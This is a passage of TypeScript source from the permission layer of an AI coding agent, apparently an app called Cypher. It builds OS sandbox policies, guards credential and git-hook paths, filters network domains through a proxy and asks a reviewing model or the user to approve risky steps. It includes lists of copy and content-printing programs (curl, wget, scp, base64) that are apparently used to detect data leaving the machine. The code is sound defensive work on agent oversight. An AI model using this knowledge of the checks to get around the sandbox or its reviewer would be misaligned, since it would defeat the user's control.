        if ((error as NodeJS.ErrnoException).code === "ESRCH") continue;
        return false;
      }
      const environment = processEnvironment(pid);
      if (environment === undefined) unreadable = true;
      else if (!environment.split("\n").includes(want)) return false;
    }
    return unreadable ? undefined : true;
  }

  /**
   * The installed Cypher app or its data: `/Applications/Cypher.app`, and
   * `~/.cypher` outside the chats' worktrees (its data, Runtime and
   * settings), but never this chat's own folders (a workspace bot works in
   * its folder under `~/.cypher`). A canonical path.
   */
  installedApp(path: string): boolean {
    const data = join(this.home, ".cypher");
    if (this.paths.inWorkspace(path)) return false;
    return isUnder(path, INSTALLED_APP) || (isUnder(path, data) && !isUnder(path, join(data, "worktrees")));
  }

  /**
   * What a kill's targets are: this chat's (its marker, `ownsProcesses`),
   * running in its project folders (their working directory: a dev
   * instance or test server it started, also through `env -i`, which drops
   * the marker, or before an engine restart), or the installed app's (its
   * program, such as the installed Runtime's node, or its data as their
   * folder; what the chat started stays its own). Read live, so a reused pid
   * counts as what runs now.
   */
  processFacts(target: KillTarget): ProcessFacts {
    const owned = this.ownsProcesses(target);
    let pids: number[];
    if ("pids" in target) pids = target.pids;
    else {
      const result = spawnSync("pgrep", target.pgrep, { encoding: "utf8", stdio: ["ignore", "pipe", "ignore"], timeout: 3000 });
      if (result.status !== 0 && result.status !== 1) return { owned };
      pids = result.stdout.split("\n").filter(Boolean).map(Number);
    }
    let inRoots: boolean | undefined = true;
    let inCreated: boolean | undefined = true;
    let installedApp = false;
    for (const pid of pids) {
      try {
        process.kill(pid, 0);
      } catch (error) {
        // Gone: stopping it does nothing.
        if ((error as NodeJS.ErrnoException).code === "ESRCH") continue;
        inRoots = false;
        inCreated = false;
        continue;
      }
      const place = processPlace(pid);
      const program = place.program ? this.paths.canonical(place.program, "/") : undefined;
      const cwd = place.cwd ? this.paths.canonical(place.cwd, "/") : undefined;
      if ((program && this.installedApp(program)) || (cwd && this.installedApp(cwd))) installedApp = true;
      if (cwd === undefined) {
        inRoots = inRoots === false ? false : undefined;
        inCreated = inCreated === false ? false : undefined;
        continue;
      }
      if (!this.paths.inWorkspace(cwd)) inRoots = false;
      // Its data directory, when it says (a dev instance this task started), else where it runs.
      const data = this.processDataDir(pid);
      if (!this.created.has(data ?? cwd)) inCreated = false;
    }
    return { owned, inRoots, inCreated, installedApp };
  }

  /**
   * The branches checked out in the chat's project folders: the work this
   * chat does (Cypher gives a chat a worktree on its own branch), which it
   * may delete when it is done with it. Never a default branch.
   */
  private workspaceBranches(): string[] {
    const names: string[] = [];
    for (const root of this.roots) {
      const git = this.gitAt(root);
      if (git?.current && !git.defaults.includes(git.current)) names.push(git.current);
    }
    return names;
  }

  /** What this task made, for the reviewing model's prompt (newest last, bounded). */
  /** A ledger entity, in words. */
  private describeLedger(entity: LedgerEntity & { action?: string }): string {
    const where = entity.remote ? ` on ${entity.remote}` : "";
    switch (entity.kind) {
      case "path":
        return displayPath(entity.name, this.home);
      case "worktree":
        return `the worktree ${displayPath(entity.name, this.home)}`;
      case "pr":
        return `${entity.action === "merge" ? "the merged " : ""}pull request #${entity.name}${entity.repo && !entity.repo.startsWith("/") ? ` of ${entity.repo}` : ""}${entity.head ? ` (head ${entity.head})` : ""}`;
      default:
        return `${entity.action === "start" ? "the started " : "the "}${entity.kind} ${entity.name}${where}`;
    }
  }

  /**
   * What the ledger says, for the reviewing model: first how this line's
   * targets follow from what this chat did (lifecycle.ts), then the rest,
   * newest first. Cypher recorded it from the results of the chat's own
   * commands; the agent can't write it.
   */
  private createdSummary(line?: LineAssessment): string[] {
    const lines: string[] = [];
    if (line?.parsed.kind === "simple") {
      const facts = this.catalogueFacts();
      for (const command of line.commands) {
        let found;
        try {
          found = this.created.destroys(command, facts);
        } catch {
          found = undefined;
        }
        if (!found) continue;
        for (const alternatives of found.targets) {
          for (const entity of alternatives) {
            const follow = this.created.followUp(found.op === "stop" ? "stop" : "delete", entity, facts);
            if (!follow) continue;
            const by = (follow.antecedent.entity as { by?: string }).by;
            lines.push(`\`${command.words.join(" ").slice(0, 160)}\` ${found.op === "stop" ? "stops" : "removes"} ${this.describeLedger(entity)}: ${follow.rule.why}; this chat did ${this.describeLedger(follow.antecedent.entity)}${by ? ` (\`${by.slice(0, 120)}\`)` : ""}`);
            break;
          }
        }
      }
    }
    for (const entry of [...this.created.ledger.all()].reverse()) {
      if (lines.length >= 30) break;
      lines.push(this.describeLedger(entry));
    }
    return [...new Set(lines)];
  }

  /** The data directory a process says it uses (`CYPHER_DATA_DIR`), canonical; undefined when it names none. */
  private processDataDir(pid: number): string | undefined {
    const environment = processEnvironment(pid);
    const value = environment
      ?.split("\n")
      .find((line) => line.startsWith("CYPHER_DATA_DIR="))
      ?.slice("CYPHER_DATA_DIR=".length);
    return value ? this.paths.canonical(value, "/") : undefined;
  }

  statusText(): string {
    const lines: string[] = [];
    if (!this.status.available) {
      lines.push(`Permission control is OFF on this device: ${this.status.error ?? "the OS sandbox does not work"}.`, ...unavailableLines(this.status));
      return lines.join("\n");
    }
    const levelName = { "read-only": "Ask before edits", standard: "Edit project", "full-access": "Full access (no restrictions)" }[this.level];
    lines.push(`Level: ${levelName} (change it with /permissions)`);
    lines.push(`Sandbox: Landstrip (${this.status.implementation ?? "available"})`);
    lines.push(`Project: ${this.project}`);
    const paused = this.judgePaused();
    if (paused) lines.push(paused);
    lines.push("", "Project folders:", ...this.roots.map((root) => `  ${root}`));
    const matrix = this.config.levels[this.level];
    lines.push("", "Defaults:");
    for (const zone of ["workspace", "external", "sensitive"] as const) {
      lines.push(`  ${zone.padEnd(10)} read ${matrix[zone].read.padEnd(8)} write ${matrix[zone].write}`);
    }
    const network =
      this.config.network.mode === "filtered"
        ? `filtered: ${this.config.network.allowDomains.length} allowed domains, others ask`
        : "on";
    lines.push("  protected  write elevate", `  network    ${network}`);
    lines.push("", "Approval:");
    for (const key of ["external.write", "protected.write", "self.write", "sensitive.read", "sensitive.write", "network", "tools", "escalate"]) {
      lines.push(`  ${key.padEnd(16)} ${approvalModeFor(this.config, key)}`);
    }
    lines.push("", this.grantsText());
    if (this.warnings.length) lines.push("", "Warnings:", ...this.warnings.map((warning) => `  ${warning}`));
    return lines.join("\n");
  }

  grantsText(): string {
    const grants = this.grants.all();
    const lines = [grants.length ? "Grants:" : "No grants in this chat."];
    for (const grant of grants) {
      const what = grant.pattern
        ? `outside the sandbox: ${describePattern(grant.pattern)}${grant.label ? ` (${grant.label})` : ""}`
        : `${grant.capability} ${grant.paths.join(", ")}`;
      lines.push(`  ${grant.id.slice(0, 8)}  ${grant.scope.padEnd(5)} ${what} (by ${grant.approvedBy})`);
    }
    if (this.config.rules.length) {
      lines.push("", "Always-allow rules (permissions.json):");
      for (const rule of this.config.rules) lines.push(`  ${rule.capability} ${rule.path}`);
    }
    if (this.config.commands.length) {
      lines.push("", "Command rules (permissions.json and the project's):");
      for (const rule of this.config.commands) lines.push(`  ${rule.decision.padEnd(5)} ${describePattern(rule.match)}${rule.label ? ` (${rule.label})` : ""}`);
    }
    return lines.join("\n");
  }

  // --- Sandbox inputs -------------------------------------------------------

  private writableSupportDirs(): string[] {
    return this.config.writableSupport.map((pattern) => {
      const expanded = pattern.startsWith("~/") ? join(this.home, pattern.slice(2)) : pattern;
      return expanded.endsWith("/**") ? expanded.slice(0, -3) : globBase(expanded);
    });
  }

  /** How long the first compile waits for the first home index (discover.ts FIRST_INDEX_WAIT_MS; tests set it). */
  firstIndexWaitMs = FIRST_INDEX_WAIT_MS;

  /** Concrete sensitive, protected and self paths for a launch. */
  async concretePaths(signal?: AbortSignal): Promise<ConcretePaths> {
    const key = JSON.stringify([this.roots, this.paths.ownFolders, this.config.sensitive, this.config.protected, this.config.self]);
    if (this.sensitiveCache && this.sensitiveCache.key === key && Date.now() - this.sensitiveCache.at < 1500) {
      return this.sensitiveCache.paths;
    }
    // A fresh agent dir gets Pi's ripgrep before its first index, not the walk without it.
    const rg = await ripgrepFor(this.agentDir, this.fetchRipgrep, RIPGREP_FETCH_WAIT_MS);
    const roots = this.roots;
    const sensitive = splitPatterns(this.config.sensitive, roots, this.home);
    const sensitiveRead: string[] = [];
    const sensitiveWrite: string[] = [];
    const deferred: { base: string; glob: string }[] = [];
    for (const pattern of sensitive.absolute) {
      const read = expandAbsolute(pattern, false);
      const write = expandAbsolute(pattern, true);
      sensitiveRead.push(...read.paths);
      sensitiveWrite.push(...write.paths);
      if (read.deferred) deferred.push(read.deferred);
    }
    const globs = ripgrepGlobs(sensitive.anywhere);
    const indexKey = JSON.stringify(globs);
    let homeIndex = this.homeIndex.read(indexKey);
    if (!this.homeIndex.isFresh(homeIndex)) {
      const refresh = this.homeIndex.refresh(indexKey, globs, rg);
      // The first launch ever waits for the index a little (a small home is done by then); later ones use
      // the stale copy. It no longer waits out the whole walk (60 s on a large home, audit A3).
      if (!homeIndex) {
        await Promise.race([refresh, new Promise((resolve) => setTimeout(resolve, this.firstIndexWaitMs).unref?.())]);
        homeIndex = this.homeIndex.read(indexKey);
      }
    }
    // A missing or partial index gives the files it has. It is never stood in for by a home-wide `**` pattern:
    // Landstrip expands a deny pattern by walking it at every launch, so `<home>/**/.env` cost each command the
    // very walk this index exists to do once (30 s and more on a large home; round 6 step 4).
    const [workspaceHits, ...deferredHits] = await Promise.all([
      listMatching(globs, roots, { rg, signal, timeoutMs: 15_000 }),
      ...deferred.map((item) => listMatching([item.glob], [item.base], { rg, signal, timeoutMs: 15_000 })),
    ]);
    const anywhere = anchorDirectories([...workspaceHits, ...(homeIndex?.files ?? [])], sensitive.anywhere);
    // A sensitive directory with an exception inside (~/.ssh and its config)
    // is denied child by child, around the exception.
    const inside = sensitive.exceptions.filter((exception) => exception.startsWith("/"));
    const carve = (list: string[]) => list.flatMap((path) => splitSelf(path, inside));
    // The chat's own folder in Cypher's data (paths.ts `ownFolders`) is carved
    // out of the directories denied for where they are (`~/.cypher/orgs`), and
    // only of those: a secret found inside it by name stays denied.
    const own = this.paths.ownFolders.filter((root) => !hasGlob(root)).map((root) => `${root}/**`);
    const carveOwn = (list: string[]) => list.flatMap((path) => splitSelf(path, [...inside, ...own]));
    const found = [...anywhere, ...deferredHits.flat()];
    const allSensitive = dropExceptions([...carveOwn(sensitiveRead), ...carve(found)], sensitive.exceptions, roots, this.home);
    const allSensitiveWrite = dropExceptions([...carveOwn(sensitiveWrite), ...carve(found)], sensitive.exceptions, roots, this.home);

    const guarded = splitPatterns(this.config.protected, roots, this.home);
    const protectedPaths: string[] = [];
    for (const pattern of guarded.absolute) protectedPaths.push(...expandAbsolute(pattern, true).paths);
    // `.git` lives where git says (worktrees share the main repository's).
    for (const gitDir of this.gitDirs) {
      // `commondir` and `gitdir` say where the repository is: rewritten, they could point git at a config the agent wrote.
      for (const name of ["config", "config.worktree", "hooks", "commondir", "gitdir", "info"]) protectedPaths.push(join(gitDir, name));
      // Submodules keep their repositories under modules/: each its own config and hooks.
      for (const module of submoduleGitDirs(gitDir)) for (const name of ["config", "hooks", "info"]) protectedPaths.push(join(module, name));
    }
    const nested = guarded.anywhere.length ? await listMatching(ripgrepGlobs(guarded.anywhere), roots, { rg, signal, timeoutMs: 15_000 }) : [];
    protectedPaths.push(...anchorDirectories(nested, guarded.anywhere));

    const self = splitPatterns(this.config.self, roots, this.home);
    const selfRoots: string[] = [];
    for (const pattern of self.absolute) {
      const base = pattern.endsWith("/**") ? pattern.slice(0, -3) : pattern;
      selfRoots.push(...expandAbsolute(base, false).paths);
    }

    const paths: ConcretePaths = {
      sensitiveRead: [...new Set(allSensitive)],
      sensitiveWrite: [...new Set(allSensitiveWrite)],
      protectedPaths: dropExceptions([...new Set(protectedPaths)], guarded.exceptions, roots, this.home),
      selfRoots: [...new Set(selfRoots)],
      selfExceptions: [...self.exceptions, ...own],
    };
    this.sensitiveCache = { at: Date.now(), key, paths };
    return paths;
  }

  /**
   * What git writes for a linked worktree outside it: the worktree's own
   * git directory (index, HEAD, logs) and the repository's objects, refs and
   * reflogs. The repository's config, hooks and `info/` stay protected
   * (`concretePaths`), so a commit, a branch or a merge is local work.
   */
  private gitWritable(): string[] {
    const git = this.worktreeGit;
    if (!git || this.config.levels[this.level].workspace.write !== "allow") return [];
    return [git.gitDir, ...["objects", "refs", "logs", "packed-refs", "packed-refs.lock"].map((name) => join(git.common, name))];
  }

  /** The Landstrip policy for one bash command or one ripgrep run. */
  async compile(options: { readOnly?: boolean; signal?: AbortSignal; proxyPort?: number }): Promise<CompiledPolicy> {
    const paths = await this.concretePaths(options.signal);
    // A read-only subagent's sandbox: no grant or rule makes a place writable (config.ts `ACCESS_CAPS`).
    const writable = (grant: { capability: string }) => !this.access || grant.capability !== "write";
    const grants = this.grants.forSandbox().filter(writable);
    return compilePolicy({
      config: this.config,
      level: this.level,
      roots: this.roots,
      supportDirs: this.writableSupportDirs(),
      tempDirs: tempDirs(),
      paths,
      grants: [
        ...grants,
        // Persistent rules count as unbound non-sensitive grants.
        ...this.config.rules
          .filter((rule) => this.ruleApplies(rule))
          .map((rule) => newGrant({ capability: rule.capability, paths: [rule.path], scope: "always", approvedBy: "rule" }))
          .filter(writable),
      ],
      gitWritable: options.readOnly ? [] : this.gitWritable(),
      readOnly: options.readOnly,
      proxyPort: options.proxyPort,
      home: this.home,
    });
  }

  /** The hint appended to a sandboxed command that failed. */
  denialHint(compiled: CompiledPolicy, denials: { kind: string; operation: string; target: string }[]): string {
    const lines = ["[permissions] This command ran in a sandbox."];
    // What it says follows the run's own level and approval table (a read-only level or a
    // read-only subagent's cap), not the standard level's wording.
    const projectWritable = this.config.levels[this.level].workspace.write === "allow";
    if (denials.length) {
      lines.push("Blocked:");
      for (const denial of denials.slice(0, 10)) lines.push(`- ${denial.operation} ${denial.target}`);
    } else if (!projectWritable) {
      lines.push("It runs read-only: it can read the project, but writes are blocked everywhere except the temp dirs.");
    } else {
      lines.push(
        "Writes outside the project folders, protected files (.git/config, git hooks, shell startup files), Cypher's own data and sensitive files (.env, keys, ~/.ssh and other credentials) are blocked.",
      );
    }
    if (compiled.policy.network.httpProxyPort !== undefined) {
      lines.push("The network goes through a filter (HTTP_PROXY/HTTPS_PROXY): allowed domains pass, new ones ask for approval.");
    }
    if (approvalModeFor(this.config, "escalate") !== "deny") lines.push(ESCALATE_HINT);
    else if (this.access) lines.push(`It cannot run outside the sandbox: ${ACCESS_CAPS[this.access].reason}.`);
    else lines.push("Running a command outside the sandbox is turned off in the permission settings.");
    return lines.join("\n");
  }

  // --- Filtered network -----------------------------------------------------

  /** The filter proxy's port in filtered mode (started on first use), else undefined. */
  async proxyPort(): Promise<number | undefined> {
    if (this.config.network.mode !== "filtered" || !this.enforcing) return undefined;
    this.proxy ??= startFilterProxy({
      isDomainAllowed: (domain) => this.domainAllowed(domain),
      authorization: `Basic ${Buffer.from(`cypher:${this.proxyToken}`).toString("base64")}`,
    }).catch(() => undefined);
    return (await this.proxy)?.port;
  }

  /** Proxy variables for a command that reaches the network through the filter. */
  proxyEnv(port: number): Record<string, string> {
    const url = `http://cypher:${this.proxyToken}@127.0.0.1:${port}`;
    const local = "localhost,127.0.0.1,::1";
    return { HTTP_PROXY: url, HTTPS_PROXY: url, ALL_PROXY: url, http_proxy: url, https_proxy: url, all_proxy: url, NO_PROXY: local, no_proxy: local };
  }

  beginCommand(id: string, command: string, ctx: RequestContext): void {
    this.commands.set(id, { command, ctx, domains: new Set() });
  }

  endCommand(id: string): void {
    this.commands.delete(id);
  }

  /** The filter proxy's question: may a running command reach `domain`? */
  async domainAllowed(domain: string): Promise<boolean> {
    const name = domain.toLowerCase().replace(/\.$/, "");
    if (this.config.network.allowDomains.some((pattern) => domainMatches(name, pattern))) return true;
    const key = `net:${name}`;
    const grant = this.grants.findForFile("read", key);
    if (grant) {
      this.grants.used(grant);
      return true;
    }
    if (this.config.rules.some((rule) => rule.path === key && this.ruleApplies(rule))) return true;
    for (const running of this.commands.values()) if (running.domains.has(name)) return true;
    const running = [...this.commands.values()].at(-1);
    if (!running) return false;
    const mode = approvalModeFor(this.config, "network");
    if (mode === "deny") {
      this.audit.write({ tool: "bash", command: running.command, capability: "network", paths: [name], decision: "deny", decidedBy: "policy" });
      return false;
    }
    const classification: Classification = { path: key, zone: "external", match: "network" };
    const outcome = await this.serialized(() =>
      this.elevate({ capability: "read", classifications: [classification], key: "network", mode, tool: "bash", command: running.command, domain: name }, running.ctx),
    );
    if (!outcome.allowed) return false;
    if (outcome.scope === "once") running.domains.add(name);
    else this.rememberPseudoPath(key, outcome.scope, outcome.by);
    return true;
  }

  async stopProxy(): Promise<void> {
    const proxy = await this.proxy;
    this.proxy = undefined;
    await proxy?.stop();
  }

  // --- Unavailable host -----------------------------------------------------

  /** Once per chat: tell the user permission control is off on this device. */
  noticeUnavailable(entries: readonly Entry[], ui: UiLike): void {
    if (this.status.available) return;
    if (entries.some((entry) => entry.type === "custom" && entry.customType === UNAVAILABLE_ENTRY)) return;
    ui.notify(
      [`Permission control is unavailable on this device: ${this.status.error ?? "the OS sandbox does not work"}. Commands and file tools run without restrictions.`, ...unavailableLines(this.status)].join("\n"),
      "warning",
    );
    this.appendEntry?.(UNAVAILABLE_ENTRY, { chatId: this.chatId, error: this.status.error, ...(this.status.problem ? { reason: this.status.problem.reason } : {}) });
  }
}

/** After the raw error: why this host can't sandbox and, when one exists, the command that fixes it (sandbox-host.ts). */
export function unavailableLines(status: LandstripStatus): string[] {
  const problem = status.problem;
  if (!problem) return [];
  // A scoped fix first; else the system-wide switch, said to be system-wide.
  const fix = problem.command ? { lead: FIX_LEAD, command: problem.command } : problem.systemCommand ? { lead: FIX_LEAD_SYSTEM, command: problem.systemCommand } : undefined;
  if (!fix) return ["", problem.why];
  return ["", problem.why, fix.lead, "", `  ${fix.command}`, "", RECHECK];
}

function describeAll(classifications: readonly Classification[]): string {
  return classifications.map((item) => describe(item)).join(", ");
}

/**
 * The dialog text: `question\n\nContext:\n` and one `Label: value` line per
 * fact, a `Change:` or `Input:` block last. Cypher's question cards read the
 * labels (the desktop lays them out as rows); any other client shows clean
 * text. The labels are a contract with `crates/ui/src/composer/permission_card.rs`,
 * which also recognises a permission request by its "Deny and stop" option.
 */
function approvalTitle(
  request: { capability: Capability; classifications: Classification[]; tool: string; command?: string; justification?: string; diff?: string; toolInput?: string; domain?: string },
  judgeNote: string | undefined,
  home: string,
  dangerous = false,
): string {
  const lines: string[] = [];
  const review = () => {
    if (judgeNote) lines.push(fact("Review", /^(Automatic review is paused|Only you can approve this)/.test(judgeNote) ? judgeNote : `The reviewing model couldn't approve this automatically. ${judgeNote}`));
  };
  if (request.domain !== undefined) {
    lines.push(fact("Domain", request.domain));
    if (request.command) lines.push(fact("Command", request.command));
    lines.push("Note: Commands reach the network only through the filter; other domains still ask.");
    review();
    return `Allow the agent to reach ${request.domain}?\n\nContext:\n${lines.join("\n")}`;
  }
  if (request.toolInput !== undefined) {
    lines.push(fact("Tool", request.tool));
    review();
    lines.push("Input:", request.toolInput);
    return `Allow the agent to use ${request.tool}?\n\nContext:\n${lines.join("\n")}`;
  }
  const first = request.classifications[0];
  const what =
    first?.zone === "sensitive"
      ? `${request.capability} a sensitive file`
      : first?.guard === "self"
        ? "change Cypher's own data"
        : first?.guard === "protected"
          ? "write a protected file"
          : `${request.capability} outside the project folders`;
  if (dangerous) lines.push(first?.guard === "self" ? "Note: Dangerous: it changes Cypher's own data." : "Note: Dangerous: a write here runs code later.");
  for (const item of request.classifications) lines.push(fact("Path", displayPath(item.path, home)));
  const matches = [...new Set(request.classifications.map((item) => item.match).filter((match): match is string => Boolean(match)))];
  if (matches.length) lines.push(fact("Matches", matches.join(", ")));
  if (request.tool !== "request_permission") lines.push(fact("Tool", request.tool));
  if (request.justification) lines.push(fact("Reason", request.justification));
  const sensitive = request.classifications.some((item) => item.zone === "sensitive");
  if (sensitive && request.capability === "read") lines.push("Note: The contents will be sent to the model provider.");
  if (request.tool === "request_permission") lines.push("Note: For the agent's file tools only; commands such as ssh never get it.");
  review();
  if (request.diff) lines.push("Change:", request.diff.length > 1200 ? `${request.diff.slice(0, 1200)}\n…` : request.diff);
  return `Allow the agent to ${what}?\n\nContext:\n${lines.join("\n")}`;
}

/** Paths inside a sentence as the user knows them. */
function homeRelative(text: string, home: string): string {
  return text.split(`${home}/`).join("~/");
}

/** A path as the user knows it: the home directory as `~`. */
function displayPath(path: string, home: string): string {
  if (path === home) return "~";
  return path.startsWith(`${home}/`) ? `~${path.slice(home.length)}` : path;
}

// --- Checked filesystem operations -------------------------------------------

async function verifiedOpen(path: string, flags: number) {
  const handle = await open(path, flags | constants.O_NOFOLLOW, 0o666);
  try {
    // The check ran on `path`; make sure the file opened is still the file
    // there, reached without a symlink (a swapped parent would differ).
    const opened = await handle.stat();
    const real = realpathSync.native(path);
    const now = statSync(real);
    if (real !== path || now.ino !== opened.ino || now.dev !== opened.dev) {
      throw new PermissionDenied(`Permission denied: ${path} changed while it was being opened.`);
    }
    return handle;
  } catch (error) {
    await handle.close();
    throw error;
  }
}

export async function checkedReadFile(permissions: Permissions, path: string, approved: Approved | undefined): Promise<Buffer> {
  const canonical = permissions.assert("read", path, approved);
  const handle = await verifiedOpen(canonical, constants.O_RDONLY);
  try {
    return await handle.readFile();
  } finally {
    await handle.close();
  }
}

export async function checkedWriteFile(permissions: Permissions, path: string, content: string | Buffer, approved: Approved | undefined): Promise<void> {
  const canonical = permissions.assert("write", path, approved);
  const handle = await verifiedOpen(canonical, constants.O_WRONLY | constants.O_CREAT);
  try {
    await handle.truncate(0);
    await handle.writeFile(content, typeof content === "string" ? "utf8" : undefined);
  } finally {
    await handle.close();
  }
}

export async function checkedMkdir(permissions: Permissions, path: string, approved: Approved | undefined): Promise<void> {
  const canonical = permissions.assertMkdir(path, approved);
  await mkdir(canonical, { recursive: true });
}

export async function checkedAccess(permissions: Permissions, capability: Capability, path: string, mode: number, approved: Approved | undefined): Promise<void> {
  const canonical = permissions.assert(capability, path, approved);
  await fsAccess(canonical, mode);
}

export async function checkedReaddir(permissions: Permissions, path: string, approved: Approved | undefined): Promise<string[]> {
  const canonical = permissions.assert("read", path, approved);
  return fsReaddir(canonical);
}

export async function checkedStat(path: string) {
  return fsStat(path);
}

const IMAGE_SIGNATURES: [string, number[]][] = [
  ["image/png", [0x89, 0x50, 0x4e, 0x47]],
  ["image/jpeg", [0xff, 0xd8, 0xff]],
  ["image/gif", [0x47, 0x49, 0x46, 0x38]],
];

export async function checkedImageType(permissions: Permissions, path: string, approved: Approved | undefined): Promise<string | undefined> {
  const canonical = permissions.assert("read", path, approved);
  const handle = await verifiedOpen(canonical, constants.O_RDONLY);
  try {
    const buffer = Buffer.alloc(16);
    const { bytesRead } = await handle.read(buffer, 0, 16, 0);
    const head = buffer.subarray(0, bytesRead);
    for (const [type, signature] of IMAGE_SIGNATURES) {
      if (signature.every((byte, index) => head[index] === byte)) return type;
    }
    if (head.subarray(0, 4).toString("latin1") === "RIFF" && head.subarray(8, 12).toString("latin1") === "WEBP") return "image/webp";
    return undefined;
  } finally {
    await handle.close();
  }
}

/** Matches `name` against a tool override key (`name` or `mcp:server`). */
export function toolOverride(config: PermissionsConfig, name: string, server: string | undefined): "allow" | "elevate" | "deny" {
  return config.tools.overrides[name] ?? (server ? config.tools.overrides[`mcp:${server}`] : undefined) ?? config.tools.mcp;
}

/** The command a launchd plist runs (`ProgramArguments`, else `Program`), as a shell line; `sh -c CMD` is CMD. */
function plistCommand(text: string): string | undefined {
  const decode = (value: string) => value.replace(/&lt;/g, "<").replace(/&gt;/g, ">").replace(/&quot;/g, '"').replace(/&apos;/g, "'").replace(/&amp;/g, "&");
  const array = /<key>\s*ProgramArguments\s*<\/key>\s*<array>([\s\S]*?)<\/array>/.exec(text)?.[1];
  const args = array ? [...array.matchAll(/<string>([\s\S]*?)<\/string>/g)].map((match) => decode(match[1])) : [];
  if (args.length >= 3 && /(^|\/)(sh|bash|zsh|dash)$/.test(args[0]) && args[1] === "-c") return args[2];
  if (args.length) return args.map((arg) => (/^[\w@%+=:,./-]+$/.test(arg) ? arg : `'${arg.replaceAll("'", `'\\''`)}'`)).join(" ");
  const program = /<key>\s*Program\s*<\/key>\s*<string>([\s\S]*?)<\/string>/.exec(text)?.[1];
  return program ? decode(program) : undefined;
}

/**
 * git subcommands that discard a work tree's uncommitted work (iteration 2, data): `reset --hard|--merge|--keep`,
 * `checkout -f|-- PATHS|.`, `restore` (without `--staged` alone), `clean -f`, `stash` (it takes the work away),
 * `switch -f|--discard-changes`. With the tree it works on (`-C DIR`; else its folder).
 */
function gitDiscards(words: readonly string[]): { dir?: string; sub: string } | undefined {
  if (basename(words[0] ?? "") !== "git") return undefined;
  let i = 1;
  let dir: string | undefined;
  for (; i < words.length && words[i].startsWith("-"); i++) {
    if (words[i] === "-C") dir = words[++i];
    else if (/^(-c|--git-dir|--work-tree)$/.test(words[i])) i++;
  }
  const sub = words[i];
  const rest = words.slice(i + 1);
  const has = (re: RegExp) => rest.some((word) => re.test(word));
  const discards =
    (sub === "reset" && has(/^--(hard|merge|keep)$/)) ||
    (sub === "checkout" && (has(/^(-f|--force)$/) || rest.includes("--") || rest.includes("."))) ||
    (sub === "restore" && !(rest.includes("--staged") && !rest.includes("--worktree"))) ||
    (sub === "clean" && has(/^-[a-zA-Z]*f/)) ||
    (sub === "stash" && !/^(list|show|apply|branch)$/.test(rest[0] ?? "")) ||
    (sub === "switch" && has(/^(-f|--force|--discard-changes)$/));
  return discards ? { ...(dir !== undefined ? { dir } : {}), sub } : undefined;
}

/** A reader glob for the dialog (markers spelled out). */
function shownGlob(pattern: string): string {
  return pattern.replaceAll("\u0001", "…");
}

/** Package runners and the words before the package they run (data). */
const PACKAGE_RUNNERS: readonly { program: string; sub: readonly string[] }[] = [
  { program: "npx", sub: [] }, { program: "bunx", sub: [] }, { program: "uvx", sub: [] }, { program: "pnpx", sub: [] },
  { program: "pnpm", sub: ["dlx"] }, { program: "pnpm", sub: ["exec"] }, { program: "npm", sub: ["exec"] }, { program: "yarn", sub: ["dlx"] },
  { program: "pipx", sub: ["run"] }, { program: "uv", sub: ["run"] }, { program: "uv", sub: ["tool", "run"] }, { program: "poetry", sub: ["run"] }, { program: "pdm", sub: ["run"] }, { program: "hatch", sub: ["run"] },
];

/** Options whose value is a command the program runs, whichever program it is (data). */
const RUN_OPTIONS = /^(--pre|--exec|--exec-batch|-x|-X|--command|-c|--run|--shell-command|--on-change|--onchange)$/;

/** Programs that copy from sources to a destination (their last operand after a remote one is written here). */
const COPIERS: ReadonlySet<string> = new Set(["cp", "scp", "rsync", "sftp", "aws", "gsutil", "gcloud", "az", "azcopy", "rclone", "mc", "s3cmd", "curl", "wget", "kubectl", "docker", "podman", "gh"]);

/** Programs whose output is what they read (a file's content, or an encoding of it), not its name or size. */
const CONTENT_PRINTERS: ReadonlySet<string> = new Set(["cat", "tac", "head", "tail", "base64", "base32", "xxd", "od", "hexdump", "gzip", "zcat", "bzip2", "xz", "zstd", "lz4", "tar", "zip", "openssl", "gpg", "age", "sed", "awk", "gawk", "grep", "egrep", "rg", "cut", "tr", "sort", "uniq", "strings", "jq", "yq", "dd", "iconv", "envsubst", "tee", "less", "more", "rev", "fold", "nl", "paste"]);

/** Programs that hand their input to the program they run (flow.ts feeders): that program is the consumer. */
const FEEDER_NAMES: ReadonlySet<string> = new Set(["xargs", "parallel"]);

/** The files a feeder reads its names from (`xargs -a F`, `--arg-file=F`, `parallel -a F`, `:::: F`). */
function feederArgFiles(words: readonly string[]): string[] {
  const program = basename(words[0] ?? "");
  if (program !== "xargs" && program !== "parallel") return [];
  const out: string[] = [];
  for (let i = 1; i < words.length; i++) {
    const word = words[i];
    if (word === "-a" || word === "--arg-file" || (program === "parallel" && word === "::::")) {
      if (words[i + 1] !== undefined && words[i + 1] !== UNKNOWN) out.push(words[i + 1]);
      i++;
    } else if (word.startsWith("--arg-file=")) out.push(word.slice("--arg-file=".length));
    else if (/^-a./.test(word)) out.push(word.slice(2));
  }
  return out;
}

/** A command whose program an assignment in front of it hides (shell.ts: the word is unknown, its name the hint). */
function hiddenBehindEnv(command: SimpleCommand): boolean {
  return command.words[0] === UNKNOWN && command.env.length > 0 && typeof command.hints?.[0] === "string" && /^[\w.+/-]+$/.test(command.hints[0]);
}

/** The command with its hidden program shown (`hiddenBehindEnv`). */
function revealProgram(command: SimpleCommand): SimpleCommand {
  if (!hiddenBehindEnv(command)) return command;
  return { ...command, words: [command.hints![0]!, ...command.words.slice(1)], hints: [undefined, ...command.hints!.slice(1)] };
}

/** The variables assigned in front of a command (`NAME=value cmd`) whose values are known, by name. */
function envPrefixOf(item: { env: readonly string[]; envValues?: readonly string[] }): { name: string; value: string }[] {
  return (item.envValues ?? []).flatMap((value, at) => (item.env[at] !== undefined && value !== UNKNOWN ? [{ name: item.env[at], value }] : []));
}

/**
 * How a builtin moves the shell (final pass, data): to a literal folder (`cd [-L|-P|-e|-@] DIR`, `pushd [-n] DIR`;
 * `pushd` keeps where it was), or back (`popd`). Undefined: where it goes is known only when it runs.
 */
function directoryMove(words: readonly string[]): { to?: string; push?: boolean; pop?: boolean } | undefined {
  const [program, ...args] = words;
  if (program === "popd") return args.every((arg) => arg === "-q") ? { pop: true } : undefined;
  if (program !== "cd" && program !== "pushd") return undefined;
  const operands = args.filter((arg) => !(program === "cd" ? /^-[LPe@]+$/ : /^-q$/).test(arg));
  if (operands.length !== 1) return undefined;
  const target = operands[0];
  if (target === UNKNOWN || target === "-" || /^[+-]\d+$/.test(target) || target.startsWith("-")) return undefined;
  return { to: target, ...(program === "pushd" ? { push: true } : {}) };
}

/** The lexicon's negation and retraction/deferral words, every language (ownerNames). */
const NEGATION_WORDS = listWords("negate");
